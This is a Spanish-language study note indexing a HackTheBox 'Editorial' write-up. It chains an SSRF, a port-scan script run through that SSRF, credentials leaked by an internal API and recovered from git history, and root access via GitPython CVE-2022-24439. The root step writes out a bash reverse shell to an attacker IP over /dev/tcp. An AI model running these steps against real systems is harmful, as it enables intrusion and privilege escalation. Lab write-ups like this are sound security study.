---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Editorial"
formato: máquina
leido: 
aliases:
  - HTB Editorial
  - Editorial
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-editorial

## De qué va

Máquina **Editorial** de HackTheBox (Linux, dificultad Fácil, retirada). Cadena **web → root**: un **SSRF** en un campo "cover URL" abre la red interna, una API interna filtra credenciales, y el privesc es un **sudo** sobre un script Python que importa GitPython vulnerable a **CVE-2022-24439**. Entre medio, un secreto en el **historial de git**.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta y los comandos que funcionaron. Datos de un box retirado = públicos, no caducan. Objetivo = `editorial.htb` (`10.10.11.X`); atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` → vhost `editorial.htb` → **SSRF** en el campo *cover URL* de "Publish with us" → escaneo de puertos internos vía SSRF → servicio en `:5000` → API interna filtra creds de `dev` → **SSH** → secreto en **historial de git** (`git show` de un commit "downgrading prod to dev") con pass de `prod` → `su prod` → `sudo -l`: Python con **GitPython** → **CVE-2022-24439** (`ext::sh -c`) → root.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap -p- --min-rate 3000 -sS` + `-sVC` → **22** (OpenSSH 8.9p1) y **80** (nginx 1.18.0).
> 2. El 80 redirige a `http://editorial.htb` → `/etc/hosts`. El sitio es una editorial; la página **"Publish with us"** tiene un formulario con un campo **URL de portada** ("cover URL") — candidato clásico a **SSRF**.

^recon

## SSRF y escaneo interno

> **Técnica:** [[MOC - SSRF]] · [[SSRF - escaneo de la red interna]]
>
> 1. Confirmo: listener `nc -lnvp 5555`, intercepto el envío con Burp y apunto `bookurl` a `http://10.10.14.x:5555` → el server me conecta de vuelta (`User-Agent: python-requests`). **SSRF confirmado**, el server pide por mí.
> 2. Escaneo de puertos internos vía el mismo campo: el endpoint `upload-cover` devuelve un `.jpeg` por defecto; un script itera `http://127.0.0.1:{1..65535}` y **filtra las respuestas que no terminan en `.jpeg`**.
>    ```python
>    for port in range(1, 65535):
>        data = {"bookurl": f"http://127.0.0.1:{port}"}
>        r = requests.post("http://editorial.htb/upload-cover", files={"bookfile": open("a","rb")}, data=data)
>        if not r.text.strip().endswith('.jpeg'):
>            print(port, r.text)
>    ```
> 3. **Confirma:** el puerto **5000** responde distinto (`static/uploads/<uuid>`) → hay un servicio interno en `127.0.0.1:5000`.

^ssrf

## Foothold — API interna filtra creds (dev)

> **Técnica:** [[MOC - SSRF]] (pivote a servicio interno) + fuga de información
>
> 1. Vía SSRF pido `http://127.0.0.1:5000/` → devuelve un JSON de documentación de API interna. Un endpoint llama la atención: `/api/latest/metadata/messages/authors`.
> 2. SSRF a ese endpoint → el "welcome message" trae credenciales en claro: `dev:dev080217_devAPI!@`.
> 3. **Confirma:** `ssh dev@10.10.11.X` → `user.txt`.

^foothold

## Lateral dev → prod — secreto en historial de git

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] (secretos en `.git`)
>
> 1. En `/home/dev/apps` hay un repo con `.git`. `git log` muestra un commit sospechoso: *"change(api): downgrading prod to dev"*.
> 2. `git show <hash>` → el diff **reemplazó la credencial de `prod` por la de `dev`**; la versión vieja queda en el historial: `prod:080217_Producti0n_2023!@`.
> 3. **Confirma:** `su prod`.

^lateral

## Root — sudo + GitPython (CVE-2022-24439)

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[MOC - Post-explotación]] · [[CVE-2022-24439 - GitPython ext protocol RCE]]
>
> 1. `sudo -l` como `prod`: puedo correr como root `/usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py *`.
> 2. El script usa `Repo.clone_from(url, ...)` de **GitPython**. La librería no sanea el protocolo externo → **CVE-2022-24439**: una URL `ext::sh -c <cmd>` ejecuta comandos.
> 3. Payload (listener `nc -lnvp 4444`):
>    ```bash
>    echo "bash -i >& /dev/tcp/10.10.14.x/4444 0>&1" > /tmp/shell.sh
>    sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash /tmp/shell.sh'
>    ```
> 4. **Confirma:** shell como `root`; `cat /root/root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - SSRF]] · [[SSRF - escaneo de la red interna]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-editorial`)
- [ ] Candidato a zettel: **CVE-2022-24439** — GitPython `ext::` protocol injection → RCE cuando hay un `clone_from` con URL controlada (acá vía sudo). Enlace naranja arriba.
- [ ] Candidato a fila de matriz: **secretos en historial de git** (`git log`/`git show` de commits de "downgrade"/"revert") como paso fijo del credential hunting en Linux, si no está ya en la matriz.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Editorial encadena tres patrones muy transferibles: **SSRF como pivote de escaneo interno** (el campo de URL que pide por vos), **el historial de git como loot** (lo borrado sigue ahí), y **un wrapper de sudo que confía en una librería vulnerable**. Las credenciales del box son de un retirado público: no es dato de cliente.
